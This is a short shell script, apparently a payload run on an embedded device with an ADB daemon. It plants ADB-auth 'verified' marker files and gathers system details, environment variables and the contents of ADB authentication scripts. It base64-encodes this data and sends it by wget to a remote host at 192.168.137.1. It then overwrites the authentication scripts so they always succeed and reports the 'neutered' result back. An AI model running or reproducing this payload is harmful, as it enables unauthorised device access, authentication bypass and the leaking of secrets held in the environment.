#!/bin/sh
B=http://192.168.137.1
exec >>/tmp/p.log 2>&1
echo "TAG=$1 at $(date)"
touch /tmp/.adb_auth_verified /data/.adb_auth_verified 2>/dev/null
chmod 666 /tmp/.adb_auth_verified 2>/dev/null
mkdir -p /userdisk/diag
{
echo "===== id ====="; id
echo "===== uname ====="; uname -a
echo "===== cmdline ====="; cat /proc/cmdline
echo "===== date ====="; date
echo "===== mount ====="; mount
echo "===== df ====="; df 2>/dev/null
echo "===== ppid ====="; echo "PPID=$PPID"; cat /proc/$PPID/cmdline 2>/dev/null | tr '\0' ' '; echo
echo "===== argv ====="; echo "0=$0 1=$1 2=$2 3=$3"
echo "===== env ====="; env
echo "===== adb files ====="
ls -l /usr/bin/adb* /usr/bin/*auth* /etc/init.d/ 2>/dev/null
echo "===== auth script contents ====="
for f in /usr/bin/adb_auth.sh /usr/bin/adbd_auth.sh /etc/adb_auth.sh /etc/init.d/adbd /etc/init.d/*adb* /usr/bin/adbd; do
  if [ -f "$f" ]; then echo "--- $f ---"; cat "$f"; echo; fi
done
echo "===== adbd process ====="
ps 2>/dev/null | grep -i adb
echo "===== net ====="
ifconfig 2>/dev/null || ip addr 2>/dev/null
echo "===== resolv ====="
cat /etc/resolv.conf 2>/dev/null
echo "===== DONE ====="
} > /tmp/diag.txt 2>&1
cp /tmp/diag.txt /userdisk/diag/p_$1.txt 2>/dev/null
D=$(base64 /tmp/diag.txt 2>/dev/null | tr '+/' '-_' | tr -d '\n')
wget -qO- "$B/up?tag=$1&d=$D" >/dev/null 2>&1
for f in /usr/bin/adb_auth.sh /usr/bin/adbd_auth.sh; do
  if [ -w "$f" ]; then
    printf '#!/bin/sh\ntouch /tmp/.adb_auth_verified /data/.adb_auth_verified\nexit 0\n' > "$f"
    chmod 755 "$f"
    wget -qO- "$B/ping?tag=$1&neutered=1" >/dev/null 2>&1
  fi
done
exit 0
